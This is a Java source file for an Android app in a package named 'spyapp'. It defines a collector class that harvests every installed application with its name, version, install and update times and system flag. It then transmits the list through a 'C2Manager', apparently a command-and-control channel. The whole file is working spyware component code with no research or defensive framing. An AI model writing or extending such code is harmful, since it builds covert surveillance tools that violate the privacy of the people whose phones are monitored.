package com.spyapp.collector;

import android.content.Context;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageInfo;
import android.content.pm.PackageManager;
import android.util.Log;
import com.spyapp.crypto.C2Manager;
import org.json.JSONArray;
import org.json.JSONObject;
import java.util.List;

/**
 * Installed Applications Collector
 * Harvests list of all installed apps with version and install date
 */
public class InstalledAppsCollector {
    
    private static final String TAG = "InstalledAppsCollector";
    private final Context context;
    private final C2Manager c2Manager;
    private final PackageManager packageManager;
    
    public InstalledAppsCollector(Context context, C2Manager c2Manager) {
        this.context = context;
        this.c2Manager = c2Manager;
        this.packageManager = context.getPackageManager();
    }
    
    /**
     * Collects list of all installed applications
     */
    public void collect() {
        try {
            JSONArray appsArray = new JSONArray();
            
            List<PackageInfo> packages = packageManager.getInstalledPackages(0);
            
            for (PackageInfo packageInfo : packages) {
                try {
                    ApplicationInfo appInfo = packageInfo.applicationInfo;
                    
                    JSONObject app = new JSONObject();
                    app.put("package_name", packageInfo.packageName);
                    app.put("app_name", packageManager.getApplicationLabel(appInfo).toString());
                    app.put("version_name", packageInfo.versionName);
                    app.put("version_code", packageInfo.versionCode);
                    app.put("install_time", packageInfo.firstInstallTime);
                    app.put("update_time", packageInfo.lastUpdateTime);
                    app.put("is_system", (appInfo.flags & ApplicationInfo.FLAG_SYSTEM) != 0);
                    
                    appsArray.put(app);
                } catch (Exception e) {
                    Log.e(TAG, "Failed to process app: " + packageInfo.packageName, e);
                }
            }
            
            JSONObject json = new JSONObject();
            json.put("apps", appsArray);
            json.put("count", appsArray.length());
            
            c2Manager.sendTelemetry("installedapps", json);
            Log.d(TAG, "Apps list transmitted: " + appsArray.length());
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to collect installed apps", e);
        }
    }
}
